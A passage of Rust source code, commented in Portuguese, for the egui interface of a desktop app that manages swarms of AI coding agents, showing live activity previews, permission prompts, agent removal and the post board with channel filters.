        if l.member == COORDINATOR {
            return None;
        }
        let e = self.swarms.get(&l.id)?;
        Some(e.state(&l.member, self))
    }

    /// Resumo ao vivo do turno em andamento de uma sessão de swarm: verbo de atividade, trecho
    /// mais recente em streaming (saída de comando, texto ou raciocínio) e tempo decorrido.
    pub(super) fn swarm_live_info(&self, sid: u64) -> AgentLiveInfo {
        let running = self.busy(sid);
        let session = self.store.session(sid);
        let tokens = self.session_spend(sid).0;
        if !running {
            return AgentLiveInfo { headline: None, preview: None, is_code: false, elapsed: None, tokens };
        }
        let elapsed = self.watch.get(&sid).map(|w| fmt_elapsed(w.elapsed(self.now_s())));
        let headline = self.doing_now(sid).label().or_else(|| Some("Aguardando resposta…".to_string()));
        let (preview, is_code) = match session.and_then(|s| s.messages.last()) {
            Some(Msg::Tool { input, output: None, .. }) => {
                let tail = self.live_tail.get(&sid).and_then(|lines| lines.iter().rev().find(|l| !l.trim().is_empty())).cloned();
                let line = tail.or_else(|| {
                    let t = short_target(input);
                    (!t.is_empty()).then_some(t)
                });
                (line.map(|l| agent::clip(l.trim(), 140)), true)
            }
            Some(Msg::Assistant { text }) => {
                let line = text.lines().rev().find(|l| !l.trim().is_empty()).map(|l| agent::clip(l.trim(), 140));
                (line, false)
            }
            Some(Msg::Thinking { text, .. }) => {
                let line = text.lines().rev().find(|l| !l.trim().is_empty()).map(|l| agent::clip(l.trim(), 140));
                (line, false)
            }
            _ => (self.live_tail.get(&sid).and_then(|lines| lines.iter().rev().find(|l| !l.trim().is_empty())).map(|l| agent::clip(l.trim(), 140)), true),
        };
        AgentLiveInfo { headline, preview, is_code, elapsed, tokens }
    }

    /// Pedidos que esperam a pessoa neste swarm: agentes pedindo permissão ou resposta e
    /// integrações por confirmar.
    fn swarm_pending(&self, e: &Engine) -> Vec<String> {
        e.roster.active().filter(|m| self.asks.contains_key(&m.spec.session_id) || matches!(m.land, Some((LandState::Asked, _)))).map(|m| m.spec.name.clone()).collect()
    }

    /// A pessoa confirmou a remoção de um agente (diálogo).
    pub(super) fn swarm_remove_agent(&mut self, swarm: &str, name: &str) {
        let Some(mut e) = self.swarms.remove(swarm) else { return };
        let r = e.person_remove(name, self);
        self.swarms.insert(swarm.to_string(), e);
        match r {
            Ok(()) => self.toast_with(format!("@{name} saiu do swarm."), ToastIcon::Ok, None),
            Err(t) => self.toast_with(t, ToastIcon::Error, None),
        }
    }

    /// A sessão vai ser apagada: se era de um agente, ele fica como removido no swarm.
    pub(super) fn swarm_session_deleted(&mut self, sid: u64) {
        let Some(id) = self.swarm_of(sid) else { return };
        let Some(mut e) = self.swarms.remove(&id) else { return };
        e.session_deleted(sid, self);
        self.swarms.insert(id, e);
    }

    pub(super) fn swarm_panel(&mut self, ui: &mut Ui) {
        let Some(sid) = self.store.selected_session else { return };
        let Some(id) = self.swarm_of(sid) else { return };
        // Fora do `App` durante o desenho: as ações usam o `App` como `Host` do motor.
        let Some(mut e) = self.swarms.remove(&id) else { return };
        let mut acts = Vec::new();
        self.swarm_panel_body(ui, &e, &mut acts);
        for a in acts {
            self.swarm_act(&mut e, a);
        }
        self.swarms.insert(id, e);
    }

    fn swarm_act(&mut self, e: &mut Engine, act: Act) {
        match act {
            Act::Open(s) => self.select_session(s),
            Act::Stop(s) => App::stop(self, s),
            Act::Ask(s, ok) => {
                if let Some(a) = self.asks.remove(&s) {
                    self.answer_ask(s, a, if ok { Reply::Approve } else { Reply::Reject }, if ok { "Você permitiu" } else { "Você recusou" });
                }
            }
            Act::Model(name, model) => match e.person_model(&name, &model, self) {
                Ok(()) => self.toast_with(format!("@{name} agora usa {model}."), ToastIcon::Ok, None),
                Err(t) => self.toast_with(t, ToastIcon::Error, None),
            },
            Act::Land(name) => {
                if let Err(t) = e.person_land(&name, self) {
                    self.toast_with(t, ToastIcon::Error, None);
                }
            }
            Act::LandAnswer(name, ok) => match e.land_decided(&name, ok, self) {
                Ok(t) => self.toast_with(t, ToastIcon::Ok, None),
                Err(t) => self.toast_with(t, ToastIcon::Error, None),
            },
            Act::Remove(name) => {
                let Some(m) = e.roster.get(&name) else { return };
                let lose = if m.spec.workspace == Workspace::Same {
                    "Ele para de trabalhar e sai do swarm.".to_string()
                } else {
                    match Host::work_pending(self, m.spec.session_id) {
                        Ok(w) if !w.is_empty() => format!("A pasta própria dele é apagada, com o que não foi integrado ({}).", crate::swarm::worktree::describe(&w)),
                        _ => "Ele sai do swarm e a pasta própria dele é apagada.".to_string(),
                    }
                };
                self.dialog = Some(Dialog::RemoveAgent { swarm: e.id().to_string(), name, lose });
            }
            Act::Filter(name) => {
                self.swarm_ui.agent = Some(name);
                self.swarm_ui.pair = None;
                self.swarm_ui.tab = SwarmTab::Board;
            }
            Act::Limits(tokens, max) => match e.person_limits(tokens, max, self) {
                Ok(()) => {
                    self.swarm_ui.limits = None;
                    self.toast_with("Limites do swarm salvos.", ToastIcon::Ok, None);
                }
                Err(t) => self.toast_with(t, ToastIcon::Error, None),
            },
            Act::FilterPair(a, b) => {
                self.swarm_ui.agent = Some(a);
                self.swarm_ui.pair = Some(b);
                self.swarm_ui.channel = None;
                self.swarm_ui.tab = SwarmTab::Board;
            }
            Act::Archive => {
                let mut n = 0;
                for m in &e.roster.members {
                    if let Some(s) = self.store.session_mut(m.spec.session_id).filter(|s| !s.archived) {
                        s.archived = true;
                        n += 1;
                    }
                }
                self.mark_dirty();
                self.swarm_ui.open = false;
                self.toast_with(format!("{} do swarm {}. Elas ficam nas arquivadas do projeto.", plural(n, "sessão", "sessões"), if n == 1 { "arquivada" } else { "arquivadas" }), ToastIcon::Ok, None);
            }
            Act::Jump(n) => {
                self.swarm_ui.tab = SwarmTab::Board;
                self.swarm_ui.query.clear();
                self.swarm_ui.agent = None;
                self.swarm_ui.pair = None;
                self.swarm_ui.channel = None;
                self.swarm_ui.jump = Some(n);
            }
        }
    }

    fn swarm_panel_body(&mut self, ui: &mut Ui, e: &Engine, acts: &mut Vec<Act>) {
        let p = self.palette;
        self.swarm_ui.enter(e.id());
        self.drawn.workspace = true;
        let states: HashMap<String, State> = e.roster.members.iter().map(|m| (m.spec.name.clone(), e.state(&m.spec.name, self))).collect();
        let live = !e.meta.stopped && states.values().any(|s| matches!(s, State::Working | State::NeedsYou));
        let pending = self.swarm_pending(e);
        let posts = e.entries.iter().filter(|x| x.kind == LineKind::Post).count();
        let tab = self.swarm_ui.tab;
        self.swarm_ui.drawn = Some(tab);
        egui::Frame::new().inner_margin(Margin { left: 14, right: 14, top: 10, bottom: 10 }).show(ui, |ui| {
            ui.horizontal(|ui| {
                let title = if e.title().is_empty() { "Swarm".to_string() } else { e.title().to_string() };
                ui.scope(|ui| {
                    ui.set_max_width((ui.available_width() - 260.0).max(80.0));
                    ui.add(egui::Label::new(RichText::new(&title).font(theme::medium(theme::FS_UI)).color(p.ink)).truncate()).on_hover_text(&title);
                });
                // "Ao vivo": alguém trabalha agora. Parado e em espera dizem por que nada chega.
                let (word, color) = if e.meta.stopped {
                    ("Parado", p.text3)
                } else if !live && e.is_done() {
                    ("Concluído", p.text2)
                } else if live {
                    ("Ao vivo", p.ink)
                } else {
                    ("Em espera", p.text3)
                };
                // O ponto pulsa até ~8 px do centro: o texto começa depois disso, sem encostar.
                let g = ui.painter().layout_no_wrap(word.to_string(), FontId::proportional(theme::FS_SMALL), Color32::PLACEHOLDER);
                let (r, resp) = ui.allocate_exact_size(Vec2::new(g.size().x + 20.0, 22.0), Sense::hover());
                resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Status, true, word));
                let dot = egui::pos2(r.left() + 6.0, r.center().y);
                if live {
                    ui.painter().circle_filled(dot, 3.0, color);
                    paint_pulse(ui, ui.painter(), dot, 3.0, color);
                } else {
                    ui.painter().circle_stroke(dot, 3.0, Stroke::new(1.3, color));
                }
                ui.painter().galley(egui::pos2(r.left() + 18.0, r.center().y - g.size().y / 2.0), g, if live { p.text2 } else { p.text3 });
                ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                    if icon_button(ui, "✕", "Fechar o painel do swarm", &p).clicked() {
                        self.swarm_ui.open = false;
                    }
                    self.swarm_limits_menu(ui, e, acts);
                    if Btn::new("Projeto", Kind::Secondary).small().icon("⇄", p.text2).show(ui, &p).on_hover_text("Ver painel do projeto (Arquivos, Mudanças, Terminal, Contexto)").clicked() {
                        self.swarm_ui.open = false;
                        self.store.settings.show_workspace = true;
                        self.mark_dirty();
                    }
                });
            });
            ui.add_space(theme::SPACE_M);
            self.swarm_queue(ui, e, &pending, acts);
            if tab == SwarmTab::Data {
                // Os dados brutos (aberto pelo ⚙) não são uma aba: ficam com um ← de volta.
                ui.horizontal(|ui| {
                    if icon_button(ui, "←", "Voltar ao quadro", &p).clicked() {
                        self.swarm_ui.tab = SwarmTab::Board;
                    }
                    ui.label(RichText::new("Dados brutos").font(theme::medium(theme::FS_UI)).color(p.ink));
                });
            } else {
                let labels = [format!("Quadro\t{posts}"), format!("Agentes\t{}", e.roster.active().count()), "Grafo".to_string(), "Resumo".to_string()];
                // Alguém espera você: a aba Agentes leva o alerta.
                let items: Vec<(&str, Option<(&str, Color32)>)> = labels.iter().enumerate().map(|(i, l)| (l.as_str(), (i == 1 && !pending.is_empty()).then_some(("alert", p.text2)))).collect();
                let now = TABS.iter().position(|t| *t == tab).unwrap_or(0);
                // No Quadro, a busca, o filtro por agente e o "seguir" dividem a faixa com as abas.
                let filter = (tab == SwarmTab::Board).then(|| match (&self.swarm_ui.agent, &self.swarm_ui.pair) {
                    (Some(a), Some(b)) => format!("@{a} \u{2194} @{b}"),
                    (Some(a), None) => format!("@{a}"),
                    _ => "Agente".to_string(),
                });
                ui.horizontal(|ui| {
                    let filter = filter.as_deref().map(|f| Btn::new(f, Kind::Secondary).small().chevron());
                    let tools_w = filter.as_ref().map_or(0.0, |b| b.width(ui, &p) + 2.0 * theme::ICON_BUTTON + 3.0 * ui.spacing().item_spacing.x);
                    if let Some(k) = segmented(ui, &p, Id::unique("swarm-tabs"), ui.available_width() - tools_w, &items, now) {
                        self.swarm_ui.tab = TABS[k];
                    }
                    if let Some(filter) = filter {
                        self.swarm_board_tools(ui, e, filter);
                    }
                });
            }
            let now = TABS.iter().position(|t| *t == tab).unwrap_or(TABS.len());
            ui.add_space(theme::SPACE_M);
            tab_enter(ui, Id::unique("swarm-tabs"), now, |ui| match tab {
                SwarmTab::Board => self.swarm_board(ui, e, &states, live, acts),
                SwarmTab::Agents => {
                    self.swarm_agents(ui, e, &states, &pending, acts);
                    // Quem a busca escondeu não puxa a lista mais tarde.
                    self.swarm_ui.scroll_to = None;
                }
                SwarmTab::Graph => self.swarm_graph(ui, e, &states, acts),
                SwarmTab::Summary => self.swarm_summary(ui, e, acts),
                SwarmTab::Data => self.swarm_data(ui, e),
            });
        });
    }

    // ---------- Quadro ----------

    /// As ferramentas do Quadro na faixa das abas: a lupa (abre a busca), o filtro por agente e o
    /// "seguir". O filtro por canal fica só nos chips, logo abaixo.
    fn swarm_board_tools(&mut self, ui: &mut Ui, e: &Engine, filter: Btn) {
        let p = self.palette;
        let search_id = board_search_id();
        let open = !self.swarm_ui.query.is_empty() || ui.data(|d| d.get_temp::<bool>(search_id)).unwrap_or(false);
        if icon_toggle(ui, "⌕", if open { "Fechar a busca" } else { "Buscar nos posts" }, &p, open).clicked() {
            self.swarm_ui.query.clear();
            ui.data_mut(|d| {
                d.insert_temp(search_id, !open);
                // O campo pega o foco no quadro em que aparece.
                if !open {
                    d.insert_temp(search_id, ());
                }
            });
        }
        let b = filter.show(ui, &p).on_hover_text("Mostrar só os posts de ou para um agente");
        egui::Popup::menu(&b).show(|ui| {
            ui.set_width(ACTION_MENU_W);
            if (MenuRow { title: "Todos os agentes", selected: self.swarm_ui.agent.is_none(), ..MenuRow::default() }).show(ui, &p).clicked() {
                self.swarm_ui.agent = None;
                self.swarm_ui.pair = None;
            }
            for m in &e.roster.members {
                let name = &m.spec.name;
                let title = format!("@{name}");
                if (MenuRow { title: &title, trailing: role_label(m.spec.role), selected: self.swarm_ui.agent.as_ref() == Some(name), ..MenuRow::default() }).show(ui, &p).clicked() {
                    self.swarm_ui.agent = Some(name.clone());
                    self.swarm_ui.pair = None;
                    self.swarm_ui.channel = None;
                }
            }
        });
        let follow = self.swarm_ui.follow;
        if icon_toggle(ui, "⌄", if follow { "Seguindo o post mais novo (clique para parar)" } else { "Seguir o post mais novo" }, &p, follow).clicked() {
            self.swarm_ui.follow = !follow;
        }
    }

    fn swarm_board(&mut self, ui: &mut Ui, e: &Engine, states: &HashMap<String, State>, live: bool, acts: &mut Vec<Act>) {
        let p = self.palette;
        let id = e.id().to_string();
        // Os canais do registro (arquivados também: o que foi dito neles continua no quadro).
        let channels: Vec<String> = e.roster.channels.iter().map(|c| c.name.clone()).collect();
        // A busca abre pela lupa da faixa das abas e fica enquanto houver texto.
        if !self.swarm_ui.query.is_empty() || ui.data(|d| d.get_temp::<bool>(board_search_id())).unwrap_or(false) {
            let field = search_box(ui, &p, &mut self.swarm_ui.query, "Buscar nos posts", ui.available_width());
            if ui.data_mut(|d| d.remove_temp::<()>(board_search_id())).is_some() {
                field.request_focus();
            }
            ui.add_space(theme::SPACE_M);
        }

        // O divisor "Novas" é decidido quando o Quadro entra na tela e fica onde está até sair.
        let frame = ui.ctx().cumulative_frame_nr();
        let head_n = e.entries.iter().rev().find(|x| view::shown(x)).map_or(0, |x| x.n);
        let st = &mut self.swarm_ui;
        let on_screen = st.board_frame.is_some_and(|f| f + 1 >= frame);
        if !on_screen || st.news.as_ref().is_some_and(|(s, _)| *s != id) {
            st.news = st.seen.get(&id).filter(|n| **n < head_n).map(|n| (id.clone(), n + 1));
        }
        st.board_frame = Some(frame);
        let now_s = ui.input(|i| i.time);
        let enter_s = motion(ui.ctx(), theme::MOTION_MOVE);
        if let Some(seen) = st.seen.get(&id).copied().filter(|n| on_screen && *n < head_n && enter_s > 0.0) {
            st.arrival = Some((seen, now_s));
        }
        st.seen.insert(id.clone(), head_n);
        let news = st.news.as_ref().map_or(0, |(_, n)| *n);
        if !live && e.is_done() && !e.meta.stopped && !self.swarm_ui.done_hidden {
            self.swarm_done_card(ui, e, acts);
        }
        let st = &mut self.swarm_ui;
        // Canais como chips: o quadro aberto e cada canal, com quantos posts e quantos novos.
        if !channels.is_empty() {
            if st.chan_counts.as_ref().is_none_or(|(s, h, nw, _)| *s != id || *h != head_n || *nw != news) {
                st.chan_counts = Some((id.clone(), head_n, news, channel_counts(&e.entries, &channels, news).into()));
            }
            let counts = st.chan_counts.as_ref().map(|x| x.3.clone()).unwrap_or_else(|| Rc::from(Vec::new()));
            let mut pick: Option<Option<String>> = None;
            let out = egui::ScrollArea::horizontal().id_salt(("swarm-chips", &id)).scroll_bar_visibility(egui::scroll_area::ScrollBarVisibility::AlwaysHidden).show(ui, |ui| {
                ui.horizontal(|ui| {
                    ui.spacing_mut().item_spacing.x = 6.0;
                    if filter_chip(ui, "Tudo", st.channel.is_none() && st.agent.is_none(), &p).clicked() {
                        pick = Some(None);
                    }
                    for c in counts.iter() {
                        let base = if c.name.is_empty() { "Aberto".to_string() } else { format!("#{}", c.name) };
                        let label = if c.new > 0 { format!("{base} {} · {} novos", c.posts, c.new) } else { format!("{base} {}", c.posts) };
                        let on = st.channel.as_deref() == Some(c.name.as_str());
                        let r = filter_chip(ui, &label, on, &p);
                        if c.new > 0 {
                            ui.painter().circle_filled(egui::pos2(r.rect.right() - 3.0, r.rect.top() + 3.0), 3.0, p.accent);
                        }
                        if r.clicked() {
                            pick = Some(if on { None } else { Some(c.name.clone()) });
                        }
                    }
                });
            });
            scroll_fades_x(ui, &out, p.sidebar);
            if let Some(c) = pick {
                st.channel = c;
                st.agent = None;
                st.pair = None;
            }
            ui.add_space(theme::SPACE_M);
        }

        let narrators: HashSet<String> = e.roster.members.iter().filter(|m| m.spec.role == Role::Narrator).map(|m| m.spec.name.clone()).collect();
        let searching = !st.query.trim().is_empty();
        let width = (ui.available_width() - SCROLL_GUTTER).max(160.0);
        let key = RowsKey { swarm: id.clone(), query: st.query.trim().to_lowercase(), agent: st.agent.clone(), pair: st.pair.clone(), channel: st.channel.clone(), width: width as u32, news, compact: self.store.settings.compact_chat, open_notes: sorted(&st.notes_open) };
        let ready = st.rows.update(ui.painter(), &e.entries, &narrators, key, &p);
        if !ready {
            // Ainda medindo um quadro grande: o resto entra nos próximos quadros.
            ui.ctx().request_repaint();
        }
        if st.rows.rows.is_empty() {
            st.drawn_rows = 0;
            let filtered = !st.query.trim().is_empty() || st.agent.is_some() || st.channel.is_some();
            if filtered {
                if empty_state(ui, &p, "⌕", "Nenhum post com esse filtro.", Some("Limpar o filtro")) {
                    st.query.clear();
                    st.agent = None;
                    st.pair = None;
                    st.channel = None;
                }
            } else {
                if empty_state(ui, &p, "⌕", "Nenhum post ainda. O que os agentes disserem aparece aqui.", Some("Abrir a conversa do coordenador")) {
                    acts.extend(e.roster.get(COORDINATOR).map(|m| Act::Open(m.spec.session_id)));
                }
            }
            return;
        }
        let now_ms = store::now_ms();
        // Replay tocando no Grafo: o Quadro marca o post da vez e vai até ele quando muda.
        let replay_n = st.replay.as_ref().zip(st.points.as_ref()).and_then(|(r, (s, _, pts))| (*s == id).then(|| pts.get(r.i).copied()).flatten());
        if replay_n.is_some() && replay_n != st.replay_shown {
            st.jump = replay_n;
        }
        st.replay_shown = replay_n;
        let jump = st.jump.take_if(|_| ready);
        if jump.is_some() {
            // Seguir o mais novo prenderia a lista no fim: ir a um post desliga.
            st.follow = false;
        }
        // Agentes trabalhando agora (para o rodapé ao vivo do Quadro).
        let active_now: Vec<(String, u64, State, AgentLiveInfo)> = e
            .roster
            .active()
            .filter_map(|m| {
                let s = states.get(&m.spec.name).copied().unwrap_or(State::Waiting);
                matches!(s, State::Working).then(|| (m.spec.name.clone(), m.spec.session_id, s, self.swarm_live_info(m.spec.session_id)))
            })
            .collect();
        let live_bar_h = if active_now.is_empty() { 0.0 } else if active_now.len() == 1 && active_now[0].3.preview.is_some() { 54.0 } else { 38.0 };
        let st = &mut self.swarm_ui;
        let mut area = egui::ScrollArea::vertical().id_salt(("swarm-board", &id)).auto_shrink([false, false]).stick_to_bottom(st.follow);
        if live_bar_h > 0.0 {
            area = area.max_height((ui.available_height() - live_bar_h - 6.0).max(120.0));
        }
        if let Some(n) = jump {
            // O post pedido (ou o seguinte, se ele não é um post ou não existe).
            let k = st.rows.rows.partition_point(|r| r.end < n).min(st.rows.rows.len() - 1);
            area = area.vertical_scroll_offset((st.rows.rows[k].top - 48.0).max(0.0));
            st.flash = Some((e.entries[st.rows.rows[k].idx as usize].n, now_s));
        }
        let arrival = st.arrival.filter(|(_, at)| ((now_s - at) as f32) < enter_s);
        st.arrival = arrival;
        let flash = st.flash.filter(|(_, at)| now_s - at < FLASH_S);
        if flash.is_some() || arrival.is_some() {
            ui.ctx().request_repaint();
        } else {
            st.flash = None;
        }
        let d = density(self.store.settings.compact_chat);
        let notes_open = &st.notes_open;
        let mut fold_toggle: Option<u64> = None;
        let mut open_summary = false;
        let rows = &st.rows;
        let mut drawn = 0usize;
        let mut drawn_first = 0u64;
        let mut copied: Option<&'static str> = None;
        let out = area.show_viewport(ui, |ui, vp| {
            let (rect, _) = ui.allocate_exact_size(Vec2::new(width, rows.total.max(vp.height())), Sense::hover());
            let origin = rect.min;
            let first = rows.rows.partition_point(|r| r.top + r.h < vp.min.y);
            for row in &rows.rows[first..] {
                if row.top > vp.max.y {
                    break;
                }
                drawn += 1;
                let x = &e.entries[row.idx as usize];
                if drawn == 1 {
                    drawn_first = x.n;
                }
                let note = x.kind == LineKind::Note;
                let enter = arrival.filter(|(from, _)| x.n > *from).map_or(1.0, |(_, at)| egui::emath::easing::cubic_out(((now_s - at) as f32 / enter_s).clamp(0.0, 1.0)));
                let mut faded = ui.painter().clone();
                faded.multiply_opacity(enter);
                let painter = &faded;
                let mut y = origin.y + row.top + (1.0 - enter) * ENTER_RISE;
                if row.news {
                    let mid = y + NEWS_H / 2.0;
                    let g = tracked(painter, "Novas", FontId::proportional(theme::FS_CAPTION), p.accent, theme::TRACK_SMALL);
                    let gx = rect.right() - g.size().x - 2.0;
                    painter.line_segment([egui::pos2(origin.x, mid), egui::pos2(gx - 8.0, mid)], Stroke::new(1.0, p.accent.gamma_multiply(0.5)));
                    painter.galley(egui::pos2(gx, mid - g.size().y / 2.0), g, p.accent);
                    y += NEWS_H;
                }
                if row.fold > 0 {
                    let line = egui::Rect::from_min_size(egui::pos2(origin.x, y + 2.0), Vec2::new(width - GUTTER_R, FOLD_H - 4.0));
                    if paint_fold(ui, painter, line, row.fold, &x.text, Id::unique(("swarm-fold", &id, x.n)), &p).clicked() {
                        fold_toggle = Some(x.n);
                    }
                    continue;
                }
                if row.head {
                    let mid = y + d.head / 2.0 + 2.0;
                    let plate = egui::Rect::from_center_size(egui::pos2(origin.x + 12.0, mid), Vec2::splat((d.head - 8.0).min(22.0)));
                    let member = (!note).then(|| e.roster.get(&x.from)).flatten();
                    let (who, role) = if note { ("Slim Desktop".to_string(), "aviso do app") } else { (format!("@{}", x.from), member.map_or("", |m| role_label(m.spec.role))) };
                    if note {
                        painter.rect_filled(plate, CornerRadius::same(theme::RADIUS_S), p.hover);
                        paint_icon(painter, plate.center(), "ⓘ", 13.0, p.text3);
                    } else {
                        let st_dot = states.get(&x.from).copied().filter(|s| matches!(s, State::Working | State::NeedsYou | State::Stuck | State::Removed));
                        paint_plate(painter, plate, &x.from, &p, st_dot, p.sidebar);
                        if st_dot == Some(State::Working) {
                            paint_pulse(ui, painter, plate.right_bottom() - Vec2::splat(2.5), 3.6, state_color(State::Working, &p));
                        }
                    }
                    let name = painter.layout_no_wrap(who, theme::medium(theme::FS_UI), Color32::PLACEHOLDER);
                    let nx = origin.x + GUTTER_L;
                    let nw = name.size().x;
                    // Clique na placa ou no `@autor` abre a conversa do agente.
                    if let Some(m) = member.filter(|m| m.spec.session_id > 0) {
                        let hit = egui::Rect::from_min_max(plate.min, egui::pos2(nx + nw, plate.max.y));
                        let nr = ui.interact(hit, Id::unique(("swarm-author", &id, x.n)), Sense::click());
                        let hh = anim(ui, nr.id.with("hover"), nr.hovered());
                        painter.galley(egui::pos2(nx, mid - name.size().y / 2.0), name, p.ink.lerp_to_gamma(p.accent, hh * 0.5));
                        if nr.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(format!("Abrir a conversa de @{}", x.from)).clicked() {
                            acts.push(Act::Open(m.spec.session_id));
                        }
                    } else {
                        painter.galley(egui::pos2(nx, mid - name.size().y / 2.0), name, if note { p.text2 } else { p.ink });
                    }
                    // O canal, quando o post não está no quadro aberto.
                    let place = x.channel.as_ref().map_or(String::new(), |c| format!("#{c} · "));
                    let meta = format!("{role} · {place}{}", store::relative_time(x.at_ms, now_ms));
                    let mut room = rect.right() - GUTTER_R - (nx + nw + 8.0);
                    // A primeira de uma sequência de avisos aberta recolhe a sequência de novo.
                    if note && notes_open.contains(&x.n) {
                        let g = painter.layout_no_wrap("Recolher".into(), FontId::proportional(theme::FS_CAPTION), p.text2);
                        let r = egui::Rect::from_min_size(egui::pos2(rect.right() - GUTTER_R - g.size().x, mid - 9.0), Vec2::new(g.size().x, 18.0));
                        let resp = ui.interact(r, Id::unique(("swarm-fold-close", &id, x.n)), Sense::click());
                        resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, "Recolher os avisos do app"));
                        let h = anim(ui, resp.id.with("hover"), resp.hovered());
                        painter.galley(egui::pos2(r.left(), mid - g.size().y / 2.0), g, p.text2.lerp_to_gamma(p.ink, h));
                        focus_ring(ui, &resp, r.expand(2.0), theme::RADIUS_S, &p);
                        if resp.on_hover_cursor(egui::CursorIcon::PointingHand).clicked() {
                            fold_toggle = Some(x.n);
                        }
                        room -= r.width() + 12.0;
                    } else if member.is_some_and(|m| m.spec.role == Role::Narrator) && view::parse_view(&x.text, x.n).is_some() {
                        // Post estruturado do narrador: link discreto para abrir a aba Resumo.
                        let g = painter.layout_no_wrap("Ver resumo".into(), FontId::proportional(theme::FS_CAPTION), p.text2);
                        let r = egui::Rect::from_min_size(egui::pos2(rect.right() - GUTTER_R - g.size().x, mid - 9.0), Vec2::new(g.size().x, 18.0));
                        let resp = ui.interact(r, Id::unique(("swarm-summary-go", &id, x.n)), Sense::click());
                        let h = anim(ui, resp.id.with("hover"), resp.hovered());
                        painter.galley(egui::pos2(r.left(), mid - g.size().y / 2.0), g, p.text2.lerp_to_gamma(p.ink, h));
                        if resp.on_hover_cursor(egui::CursorIcon::PointingHand).clicked() {
                            open_summary = true;
                        }
                        room -= r.width() + 12.0;
                    }
                    paint_elided(painter, egui::pos2(nx + nw + 8.0, mid + 0.5), &meta, FontId::proportional(theme::FS_CAPTION), p.text3, room);
                    y += d.head;
                }
                let is_narrator_summary = !searching && narrators.contains(&x.from) && x.kind == LineKind::Post && view::parse_view(&x.text, x.n).is_some();
                let shown_text = board_display_text(x, narrators.contains(&x.from), searching);
                let body_color = if note || is_narrator_summary { p.text2 } else { p.ink };
                let (job, refs) = post_job(&shown_text, &p, body_color, width - GUTTER_L - GUTTER_R, d.line);
                let g = painter.layout_job(job);
                let at = egui::pos2(origin.x + GUTTER_L, y);
                let body = egui::Rect::from_min_size(at, Vec2::new(width - GUTTER_L - GUTTER_R, g.size().y));
                if let Some((n, since)) = flash
                    && n == x.n
                {
                    let t = 1.0 - ((now_s - since) / FLASH_S) as f32;
                    painter.rect_filled(body.expand2(Vec2::new(6.0, 3.0)), CornerRadius::same(theme::RADIUS_S), p.accent.gamma_multiply(0.14 * t));
                }
                painter.galley(at, g.clone(), p.ink);
                // O número do post, à direita: clique copia a referência.
                let num = egui::Rect::from_min_size(egui::pos2(rect.right() - GUTTER_R + 8.0, y), Vec2::new(GUTTER_R - 8.0, 20.0));
                let nr = ui.interact(num, Id::unique(("swarm-post-n", &id, x.n)), Sense::click());
                let label = format!("#{}", x.n);
                nr.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, format!("Copiar a referência {label}")));
                let h = anim(ui, nr.id.with("hover"), nr.hovered());
                painter.text(num.right_center(), egui::Align2::RIGHT_CENTER, &label, FontId::monospace(theme::MONO_SMALL), p.text3.lerp_to_gamma(p.ink, h));
                focus_ring(ui, &nr, num, theme::RADIUS_S, &p);
                if nr.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text("Copiar a referência").clicked() {
                    ui.ctx().copy_text(label.clone());
                    copied = Some("Referência copiada.");
                }
                let resp = ui.interact(body, Id::unique(("swarm-post", &id, x.n)), Sense::click());
                resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Label, true, format!("Post {label} de {}: {}", x.from, agent::clip(&x.text, 300))));
                // Clique num `#12` do texto leva a esse post.
                if resp.clicked() {
                    match resp.interact_pointer_pos() {
                        Some(pos) => {
                            let c = g.cursor_from_pos(pos - at).index.0;
                            if let Some((_, n)) = refs.iter().find(|(r, _)| r.contains(&c)) {
                                acts.push(Act::Jump(*n));
                            }
                        }
                        // Pelo teclado (Enter no post em foco): vai ao primeiro post citado.
                        None => acts.extend(refs.first().map(|(_, n)| Act::Jump(*n))),
                    }
                }
                focus_ring(ui, &resp, body.expand2(Vec2::new(4.0, 2.0)), theme::RADIUS_S, &p);
                if !refs.is_empty()
                    && let Some(pos) = resp.hover_pos()
                    && refs.iter().any(|(r, _)| r.contains(&g.cursor_from_pos(pos - at).index.0))
                {
                    ui.ctx().set_cursor_icon(egui::CursorIcon::PointingHand);
                }
                resp.context_menu(|ui| {
                    ui.set_width(ACTION_MENU_W);
                    if menu_item(ui, &p, "⧉", "Copiar o texto", "").clicked() {
                        ui.ctx().copy_text(x.text.clone());
                        copied = Some("Texto copiado.");
                    }
                    if menu_item(ui, &p, "⧉", &format!("Copiar a referência {label}"), "").clicked() {
                        ui.ctx().copy_text(label.clone());
                        copied = Some("Referência copiada.");
                    }
                    if !note && menu_item(ui, &p, "⌕", &format!("Só os posts de e para @{}", x.from), "").clicked() {
                        acts.push(Act::Filter(x.from.clone()));
                    }
                });
            }
        });
        scroll_fades(ui, &out, p.sidebar);
        if !active_now.is_empty() {
            ui.add_space(theme::SPACE_XS);
            let r_top = ui.cursor().min;
            ui.painter().hline(r_top.x..=r_top.x + ui.available_width(), r_top.y, Stroke::new(1.0, p.border));
            ui.add_space(theme::SPACE_S);
            if active_now.len() == 1 {
                let (name, agent_sid, _, info) = &active_now[0];
                let row_out = ui.vertical(|ui| {
                    ui.spacing_mut().item_spacing.y = 2.0;
                    ui.horizontal(|ui| {
                        let (dr, _) = ui.allocate_exact_size(Vec2::splat(LIVE_DOT), Sense::hover());
                        ui.painter().circle_filled(dr.center(), 3.0, p.ink);
                        paint_pulse(ui, ui.painter(), dr.center(), 3.0, p.ink);
                        ui.label(RichText::new(format!("@{name}")).font(theme::medium(theme::FS_SMALL)).color(p.ink));
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            if let Some(el) = &info.elapsed {
                                ui.label(tabular(ui, el, theme::FS_CAPTION, p.text3));
                            }
                            ui.with_layout(Layout::left_to_right(Align::Center), |ui| {
                                let what = info.headline.as_deref().unwrap_or("Trabalhando");
                                ui.add(egui::Label::new(RichText::new(what).size(theme::FS_SMALL).color(p.text2)).truncate());
                            });
                        });
                    });
                    if let Some(prev) = &info.preview {
                        ui.horizontal(|ui| {
                            // Alinhado ao nome, depois do ponto.
                            ui.add_space(LIVE_DOT + ui.spacing().item_spacing.x);
                            let font = if info.is_code { FontId::monospace(theme::MONO_SMALL) } else { FontId::proportional(theme::FS_CAPTION) };
                            ui.add(egui::Label::new(RichText::new(prev).font(font).color(p.text3)).truncate());
                        });
                    }
                });
